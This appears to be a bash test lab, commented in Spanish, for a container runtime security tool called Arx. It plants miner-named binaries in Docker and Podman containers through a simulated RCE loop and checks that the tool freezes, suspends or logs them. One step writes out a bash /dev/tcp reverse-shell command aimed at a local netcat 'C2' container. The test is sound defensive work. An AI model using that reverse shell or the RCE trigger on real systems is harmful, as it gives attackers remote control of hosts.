#!/usr/bin/env bash
# Lab de contenedores (W2, 0.1.0): Arx en el HOST que corre los contenedores (en CI, el runner: una VM con systemd,
# Docker y Podman), no dentro de un contenedor. Lo que mide:
#   · lo normal de los contenedores (servir, exec de un administrador, los programas de la imagen) no da alertas altas;
#   · drift crítico (un binario soltado en /tmp con nombre de minero, lanzado DESDE la aplicación): contenedor Docker
#     congelado entero, evidencia en cuarentena sin borrar nada, y `undo` lo descongela;
#   · drift alto (soltado en /opt): solo ese proceso suspendido, el contenedor sigue;
#   · docker exec de un administrador que ejecuta algo soltado: solo se registra;
#   · lo mismo que el primero en Podman.
# La «RCE» se simula con un bucle dentro del contenedor que ejecuta lo que aparece en un volumen: el binario soltado
# lo lanza un proceso del contenedor, como lo haría un exploit contra la aplicación.
#   sudo bash lab/containers-lab.sh
set -uo pipefail
cd "$(dirname "$0")/.."
[ "$(id -u)" = 0 ] || { echo "run as root"; exit 2; }
W=$(mktemp -d /var/tmp/arx-ctr-lab.XXXXXX)
export PYTHONPATH="$PWD/src" ARX_STATE_DIR="$W/state" ARX_CONFIG_DIR="$W/cfg" ARX_LANG=en
# por digest (revisión 0.1.2, S-H12), con el registro entero: podman no adivina nombres cortos
IMG=docker.io/library/$(ARX_CI_PULL= scripts/ci-image debian_slim)
WEB=docker.io/library/$(ARX_CI_PULL= scripts/ci-image nginx_alpine)
PASS=0; FAIL=0
pass() { echo "  ✓ $1"; PASS=$((PASS + 1)); }
fail() { echo "  ✗ $1"; FAIL=$((FAIL + 1)); }
check() { local name=$1; shift; if "$@"; then pass "$name"; else fail "$name"; fi; }
step() { printf '\n▸ %s\n' "$1"; }
wait_for() { local t=$1; shift; for _ in $(seq "$t"); do "$@" && return 0; sleep 1; done; return 1; }
arx() { python3 -m arx.cli "$@"; }
sweep() { arx guard --once "$@" > "$W/sweep.$((++SWEEPS)).txt" 2>&1; }
SWEEPS=0
# Lo que ya corría antes del lab es del host (en CI, los agentes del runner de GitHub: provjobd corre desde un fichero
# de /tmp ya borrado y Arx lo marca, con razón). No es lo que se mide aquí: no cuenta como falso positivo del lab.
PRE_PIDS=" $(ls /proc | grep -E '^[0-9]+$' | tr '\n' ' ') "
export PRE_PIDS
HAVE_PODMAN=$(command -v podman >/dev/null && echo 1 || echo "")

cleanup() {
    for d in /sys/fs/cgroup/system.slice/docker-*.scope /sys/fs/cgroup/machine.slice/libpod-*.scope; do
        [ -w "$d/cgroup.freeze" ] && echo 0 > "$d/cgroup.freeze"
    done
    docker rm -f arxlab-web arxlab-app arxlab-c2 >/dev/null 2>&1
    [ -n "$HAVE_PODMAN" ] && podman rm -f arxlab-papp >/dev/null 2>&1
    pkill -CONT -f '/(tmp/xmrig|opt/tool|opt/adm|data/tool|scratch/xmrig)' 2>/dev/null
    [ "${GITHUB_ACTIONS:-}" = true ] && pkill -CONT -f '/tmp/provjobd' 2>/dev/null   # el agente del runner, también
    for p in $PRE_PIDS; do  # lo del host que Arx dejó suspendido durante el lab sigue su camino
        [ "$(ps -o stat= -p "$p" 2>/dev/null | cut -c1)" = T ] && kill -CONT "$p" 2>/dev/null
    done
    [ -n "${GUARD:-}" ] && kill "$GUARD" 2>/dev/null
    nft delete table inet arx 2>/dev/null
    rm -rf "$W"
}
trap cleanup EXIT

# El «exploit»: el contenedor ejecuta lo que se deja en /trig/run.sh (desde un proceso suyo, no un docker exec).
LOOP='while true; do if [ -f /trig/run.sh ]; then mv /trig/run.sh /trig/running.sh; sh /trig/running.sh & fi; date >/dev/null; sleep 1; done'
rce() { printf '%s\n' "$2" > "$1/run.sh"; }
hostpid() { pgrep -f "^$1" | head -1; }
state_of() { ps -o stat= -p "$1" 2>/dev/null | tr -d ' '; }
cg_of() { python3 -c "import sys; from arx.modules import containers; b = containers.of_process(int(sys.argv[1])); print(b['cgroup'] if b else '')" "$1"; }
frozen() { grep -qx '1' "/sys/fs/cgroup/$1/cgroup.freeze" 2>/dev/null; }
# testigo: el contenedor tiene un cgroup que se puede leer (un CG vacío o que ya no existe no es «sin congelar»)
thawed() { [ -n "$1" ] && [ -f "/sys/fs/cgroup/$1/cgroup.freeze" ] && ! grep -qx '1' "/sys/fs/cgroup/$1/cgroup.freeze"; }
# El registro guarda el desenlace (sev, detalle, estado), no el tipo del hallazgo: se reconoce por su frase.
incident() {  # incident KIND SEV TEXT → ¿hay un incidente así?
    python3 - "$ARX_STATE_DIR/incidents.jsonl" "$@" <<'EOF'
import json, os, sys
path, kind, sev, text = sys.argv[1:5]
phrase = {"container_drift": "not in its image", "reverse_shell": "outbound connection"}[kind]
if not os.path.exists(path):
    sys.exit(1)
for line in open(path, errors="replace"):
    try:
        e = json.loads(line)
    except ValueError:
        continue
    d = str(e.get("detail") or "")
    if e.get("kind") == "incident" and e.get("sev") == sev and phrase in d and text in d:
        sys.exit(0)
sys.exit(1)
EOF
}
high_alerts() {  # altas o críticas que no son lo plantado por el lab (cada una es un falso positivo)
    python3 - "$ARX_STATE_DIR/incidents.jsonl" <<'EOF'
import json, os, re, sys
planted = re.compile(r"/tmp/xmrig|/opt/tool|/opt/adm|/data/tool|/scratch/xmrig|outbound connection: /usr/bin/bash")
host = set(os.environ.get("PRE_PIDS", "").split())
n = 0
for line in open(sys.argv[1], errors="replace") if os.path.exists(sys.argv[1]) else ():
    try:
        e = json.loads(line)
    except ValueError:
        continue
    d = str(e.get("detail") or "")
    if e.get("kind") == "incident" and e.get("sev") in ("high", "crit") and not planted.search(d):
        if "already running as root when Arx arrived" in d:   # 0.1.3: junta varios; es del host si lo son todos los que nombra
            named = re.findall(r"running since [^;]*?, pid (\d+)\)", d)
            if named and all(p in host for p in named) and " more: arx learn" not in d:
                print("    del host, anterior al lab:", d)
            else:
                n += 1
                print("    FP:", d)
            continue
        if (m := re.search(r"\(pid (\d+)\)", d)) and m.group(1) in host:
            print("    del host, anterior al lab:", d[:140])
            continue
        if os.environ.get("GITHUB_ACTIONS") == "true" and re.search(r"/tmp/provjobd\d+", d):
            print("    del runner de GitHub (nacido durante el lab):", d[:140])   # su agente corre desde /tmp borrado
            continue
        n += 1
        print("    FP:", d[:160])
sys.exit(1 if n else 0)
EOF
}

step "preparación: contenedores corriendo, aprender y sellar"
mkdir -p "$W/trig" "$W/ptrig" "$W/vol" "$ARX_CONFIG_DIR"
# configurado sin preguntas, como el mini-lab (sin proveedor de IA: lo que se mide aquí es el código)
python3 -c "from arx import config; config.write_json(config.config_dir() / 'config.json', {'llm_daily_budget': 0})"
docker pull -q "$IMG" >/dev/null && docker pull -q "$WEB" >/dev/null
docker run -d --name arxlab-web -p 18080:80 "$WEB" >/dev/null
docker run -d --name arxlab-app -v "$W/trig:/trig" -v "$W/vol:/data" --tmpfs /scratch:exec "$IMG" sh -c "$LOOP" >/dev/null
# el «C2» de la reverse shell: otro contenedor que escucha (busybox nc) y no manda nada
docker run -d --name arxlab-c2 "$WEB" sh -c 'while true; do sleep 600 | nc -l -p 4444; done' >/dev/null
if [ -n "$HAVE_PODMAN" ]; then
    podman run -d --name arxlab-papp -v "$W/ptrig:/trig" "$IMG" sh -c "$LOOP" >/dev/null || HAVE_PODMAN=""
fi
for _ in 1 2 3; do
    curl -s -o /dev/null http://127.0.0.1:18080/
    docker exec arxlab-web nginx -t >/dev/null 2>&1
    arx learn >/dev/null
    sleep 3
done
arx learn --seal > "$W/seal.txt" 2>&1
check "base sellada" grep -qi seal "$W/seal.txt"
check "la base aprendió los programas de las imágenes (no como del host)" \
    python3 -c "import json,os,sys; b=json.load(open(os.environ['ARX_STATE_DIR']+'/baseline.json')); \
s=b['sets']; sys.exit(0 if any(i.endswith('|/usr/sbin/nginx') for i in s.get('container_exec',{})) \
and '/usr/sbin/nginx' not in s.get('executables',{}) else 1)"

step "lo normal de los contenedores no da alertas altas"
curl -s -o /dev/null http://127.0.0.1:18080/
docker exec arxlab-app ls / >/dev/null
docker exec arxlab-web nginx -t >/dev/null 2>&1
sweep; sweep
check "0 alertas altas o críticas" high_alerts

step "drift crítico en Docker: el contenedor entero congelado, evidencia sin borrar, undo lo descongela"
rce "$W/trig" 'cp /bin/sleep /tmp/xmrig && exec /tmp/xmrig 600'
wait_for 15 hostpid /tmp/xmrig >/dev/null
P=$(hostpid /tmp/xmrig)
CG=$(cg_of "${P:-0}")
sweep --enforce
check "hallazgo crítico de drift" incident container_drift crit /tmp/xmrig
check "contenedor congelado ($CG)" frozen "$CG"
check "el de al lado sigue sirviendo" curl -s -o /dev/null --max-time 5 http://127.0.0.1:18080/
check "el binario sigue en el contenedor (nada se borra)" test -f "/proc/$P/root/tmp/xmrig"  # congelado: sin docker exec
check "copia como evidencia (que undo/restore nunca devuelven al host)" python3 -c "import sys; from arx.modules import response; \
sys.exit(0 if any(q['origin'] == '/tmp/xmrig' and q['copy'] for q in response.list_quarantine()) else 1)"
UNDO=$(python3 -c "from arx.modules import response; print(next((i['id'] for i in response.undoable() \
if 'not in its image' in str(i.get('detail')) and '/tmp/xmrig' in str(i.get('detail'))), ''))")
python3 -c "import sys; from arx.modules import response; ok, m = response.undo(sys.argv[1]); print(m); sys.exit(0 if ok else 1)" "$UNDO" > "$W/undo.txt" 2>&1
check "undo lo descongela" thawed "$CG"
docker restart -t 1 arxlab-app >/dev/null

step "drift alto (soltado en /opt): solo ese proceso, el contenedor sigue"
rce "$W/trig" 'cp /bin/sleep /opt/tool && exec /opt/tool 600'
wait_for 15 hostpid /opt/tool >/dev/null
P=$(hostpid /opt/tool)
CG=$(cg_of "${P:-0}")
sweep --enforce
check "hallazgo alto de drift" incident container_drift high /opt/tool
check "proceso suspendido" bash -c "[ \"\$(ps -o stat= -p $P | tr -d ' ' | cut -c1)\" = T ]"
check "contenedor NO congelado" thawed "$CG"

step "ejecutar desde un volumen o un tmpfs con exec (no está en la capa escribible): también es drift"
rce "$W/trig" 'cp /bin/sleep /data/tool && /data/tool 600 & cp /bin/sleep /scratch/xmrig4 && exec /scratch/xmrig4 600'
wait_for 15 hostpid /scratch/xmrig4 >/dev/null
sweep --enforce
check "desde un volumen: aviso medio (no se contiene: puede ser código montado)" incident container_drift med /data/tool
check "desde un tmpfs con nombre de minero: crítico" incident container_drift crit /scratch/xmrig4
docker restart -t 1 arxlab-app >/dev/null
for d in /sys/fs/cgroup/system.slice/docker-*.scope; do [ -w "$d/cgroup.freeze" ] && echo 0 > "$d/cgroup.freeze"; done

step "reverse shell dentro de un contenedor con red bridge (bash /dev/tcp): se ve y se corta"
C2=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' arxlab-c2)
rce "$W/trig" "exec bash -c 'exec bash -i >& /dev/tcp/$C2/4444 0>&1'"
wait_for 15 bash -c "pgrep -f '^bash -i' >/dev/null" || true
P=$(pgrep -f '^bash -i' | head -1)
sweep --enforce
check "hallazgo de reverse shell en el contenedor ($C2)" incident reverse_shell crit "$C2"
check "la shell queda suspendida" bash -c "[ \"\$(ps -o stat= -p ${P:-0} | tr -d ' ' | cut -c1)\" = T ]"
docker restart -t 1 arxlab-app >/dev/null

step "docker exec de un administrador que ejecuta algo soltado: solo se registra"
docker exec -d arxlab-app sh -c 'cp /bin/sleep /opt/adm && exec /opt/adm 600'
wait_for 15 hostpid /opt/adm >/dev/null
P=$(hostpid /opt/adm)
sweep --enforce
check "registrado como info" incident container_drift info /opt/adm
check "no suspendido" bash -c "[ \"\$(ps -o stat= -p $P | tr -d ' ' | cut -c1)\" != T ]"

if [ -n "$HAVE_PODMAN" ]; then
    step "Podman: drift crítico, contenedor congelado"
    rce "$W/ptrig" 'cp /bin/sleep /tmp/xmrig2 && exec /tmp/xmrig2 600'
    wait_for 15 hostpid /tmp/xmrig2 >/dev/null
    P=$(hostpid /tmp/xmrig2)
    CG=$(cg_of "${P:-0}")
    sweep --enforce
    check "hallazgo crítico de drift en Podman" incident container_drift crit /tmp/xmrig2
    check "contenedor Podman congelado ($CG)" frozen "$CG"
else
    echo "  · sin Podman en este host: se omite"
fi

step "dropper de un instante (termina antes de cualquier barrido), con el guardián corriendo: lo ve el hilo de exec"
docker restart -t 1 arxlab-app >/dev/null
for d in /sys/fs/cgroup/system.slice/docker-*.scope; do [ -w "$d/cgroup.freeze" ] && echo 0 > "$d/cgroup.freeze"; done
python3 -m arx.cli guard --enforce --interval 20 > "$W/guard-live.txt" 2>&1 &
GUARD=$!
sleep 8   # arrancado y escuchando exec
# vive 2 s y termina: el guardián barre cada 20 s, así que solo lo puede ver el hilo de exec (un proceso de
# microsegundos puede acabar antes de que el hilo lea su cgroup: eso no lo promete)
rce "$W/trig" 'cp /bin/sleep /tmp/xmrig3 && /tmp/xmrig3 2'
P=""
for _ in $(seq 40); do incident container_drift crit /tmp/xmrig3 && break; sleep 1; done
check "hallazgo crítico de un proceso que ya había terminado" incident container_drift crit /tmp/xmrig3
check "y su contenedor congelado" frozen "$(python3 -c "import sys; from arx.modules import containers; \
print(containers.identify(open('/proc/' + sys.argv[1] + '/cgroup').read())['cgroup'])" "$(docker inspect -f '{{.State.Pid}}' arxlab-app)")"
kill "$GUARD" 2>/dev/null; wait "$GUARD" 2>/dev/null

step "al final, sigue sin haber falsos positivos fuera de lo plantado"
check "0 alertas altas o críticas ajenas" high_alerts

printf '\n%s pasan · %s fallan\n' "$PASS" "$FAIL"
if [ "$FAIL" -gt 0 ]; then
    echo "── últimas salidas de guard ──"; tail -n 40 "$W"/sweep.*.txt | cut -c1-220
    [ -f "$W/guard-live.txt" ] && { echo "── guardián en marcha ──"; tail -n 40 "$W/guard-live.txt" | cut -c1-220; }
    echo "── incidentes ──"; tail -n 20 "$ARX_STATE_DIR/incidents.jsonl" | cut -c1-300
fi
[ "$FAIL" -eq 0 ]
